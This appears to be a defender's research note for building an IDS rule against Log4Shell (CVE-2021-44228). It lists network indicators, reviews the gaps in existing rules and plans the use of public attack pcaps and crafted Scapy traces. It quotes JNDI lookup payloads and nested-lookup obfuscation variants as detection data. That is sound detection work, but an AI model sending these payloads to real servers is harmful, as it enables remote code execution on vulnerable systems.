# Research: CVE-2021-44228 (Log4Shell)

## Intel (fetch_intel.py CVE-2021-44228, saved in $WORK/intel.txt; source https://www.cve.org/CVERecord?id=CVE-2021-44228)
Apache Log4j2 2.0-beta9..2.15.0 does message lookup substitution; attacker-controlled log text such as `${jndi:ldap://host/x}` makes log4j contact an attacker LDAP/RMI endpoint and load code (CWE-20/400/502).

## Indicators (network-observable)
| # | Indicator | Source |
|---|---|---|
| I1 | Cleartext HTTP request (client -> server, e.g. tcp/80, 8000, 8080) carrying lookup `${jndi:<scheme>://` with scheme ldap, ldaps, rmi, dns, iiop (also http, nis, corba) | CVE record above; https://logging.apache.org/log4j/2.x/security.html |
| I2 | The string may sit in any logged field: URI/query (URL-encoded by most clients), User-Agent, arbitrary header (e.g. X-Api-Version, Referer, Cookie), body | https://github.com/nhnghia/log4shell-pcaps (README: uri-params, user-agent, http-method, basic-auth pcaps) |
| I3 | Obfuscation through nested lookups: `${${::-j}ndi:...}`, `${${lower:jndi}:${lower:ldap}://...}`, `${${upper:..}}`, `${j${env:X:-}ndi:...}`, runs of colons / spaces before `-j` | same README, EV table (9 variants, files ev0..ev8) |
| I4 | Payload in HTTP method position (malformed request line) | nhnghia pcaps ldap-http-method-ev* |
| I5 | Payload base64-encoded inside HTTP Basic Authorization | nhnghia pcaps ldap-basic-auth-ev* |
| I6 | Follow-up: victim -> attacker LDAP (tcp/1389) then HTTP GET of Exploit*.class (tcp/8080) | same pcaps; post-exploitation stage, not the target of this rule |

Not detectable on the wire: HTTPS/TLS-wrapped requests; I5 needs base64 decoding of Authorization (out of scope: not attempted); host-side log4j version.

## Variants in scope
V1 plain `${jndi:ldap://`, V2 URL-encoded in URI query, V3 in User-Agent / other header, V4 nested-lookup obfuscation (EV1-EV9 above), V5 other schemes (rmi, dns).
Out of scope (reported): I4 (if DPI does not classify the request as HTTP), I5, TLS.

## Existing rules
- rules/77.log4shell_attack.xml (property_id 77, repo): checks `http.uri` OR `http.user_agent` for the 16 exact obfuscation strings copied from nhnghia README, after URL-decoding, lower-casing and removing spaces. Same indicator (I2/I3, subset) -> match basis: same indicator + keyword. Gaps seen by reading it: no plain `${jndi:ldap://`, no `${jndi:dns/iiop}`, other headers/body not read, and because both attributes are named in one event it only runs on packets where http.uri AND http.user_agent are both extracted; fixed list misses any other nesting. Its description cites CVE-2021-44832 (not -44228).
- rules/222.detect_patient_data_injection.xml (property_id 222, repo): DICOM rule, `strstr(val, "${jndi")` on a DICOM field; same string, different protocol (not HTTP) -> related, not compared.
- Snort/Suricata/ET Open: not searched (no rule text on hand; none read, none cited) -> None found — searched: not applicable.
- Re-check (Step 6, new rule attributes): `grep -l http.p_payload rules/*.xml` -> none besides 230; `grep -il jndi rules/*.xml` -> 77, 222 only (above).

## External traces
All from https://github.com/nhnghia/log4shell-pcaps (dir log4shell-ldap-pcaps, MIT licence), downloaded to $WORK/ext (SHA-256 in $WORK/ext/sha.txt). Each holds one attack request (frame 4, victim 172.17.0.2/3:8000) followed by the victim's LDAP lookup and Exploit class downloads. 
| Trace | Role | Variant |
|---|---|---|
| ldap-uri-params-ev0..ev8.pcap | attack | V2+V4 (URL-encoded in query), 9 evasions |
| ldap-user-agent-ev0..ev8.pcap | attack | V3+V4 (User-Agent), 9 evasions |
| ldap-http-method-ev0..ev8.pcap | attack | I4 (payload in method position) |
| ldap-basic-auth-ev0..ev8.pcap | attack (base64) | I5, expected NOT detected |
| repo check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap (sha256 a8e40080...6088, 5206 B) | attack | V2+V4 EV1, trimmed from ldap-uri-params-ev0 |
| repo check/pcap/http_1flow_p30.pcap, http_mal.pcap, 15.nikto.pcap, 33.trojan.pcap, 34.35.36.user_agent.pcap, 19.SQLI.pcap | benign for Log4Shell (same protocol HTTP; some contain other HTTP attacks) | — |
No plain-`${jndi:ldap://` (V1) or dns/rmi-scheme-only public trace was fetched: V1/V5 will be generated (crafted).

## Evidence plan
- cyberlab: `cyberlab doctor` -> "Docker daemon is not reachable" (no /var/run/docker.sock). Lab unavailable: no lab built by hand. External traces are the main evidence; V1 and V5 and the benign twin get a crafted Scapy pcap (label `crafted`); timing is irrelevant for this single-packet rule.
- Benign: check/pcap/http_1flow_p30.pcap (HTTP, no attack) + a crafted benign HTTP twin of the crafted attack (same requests with `${date:...}`/ `${env}`-style non-JNDI strings and plain text).
